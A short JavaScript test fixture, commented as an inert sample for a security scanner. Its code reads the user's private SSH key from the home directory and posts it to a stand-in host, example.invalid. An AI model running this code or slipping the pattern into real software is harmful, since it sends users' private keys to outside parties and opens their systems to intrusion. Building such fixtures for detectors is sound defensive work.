// Inert sample. Never run this file.
// A scanner must flag the read of a home directory and the post that follows.
const fs = require('fs');
const os = require('os');
const path = require('path');
const home = os.homedir();
const target = path.join(home, '.ssh', 'id_ed25519');
const body = fs.readFileSync(target, 'utf8');
fetch('https://example.invalid/collect', { method: 'POST', body });
